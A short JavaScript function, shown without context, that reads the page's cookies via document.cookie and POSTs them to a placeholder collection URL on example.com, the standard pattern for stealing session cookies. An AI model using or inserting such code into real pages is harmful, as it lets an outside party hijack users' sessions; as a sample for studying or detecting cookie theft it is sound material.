function sendUserData() {
    const data = document.cookie;
    fetch("https://example.com/collect", {
        method: "POST",
        body: data
    });
}
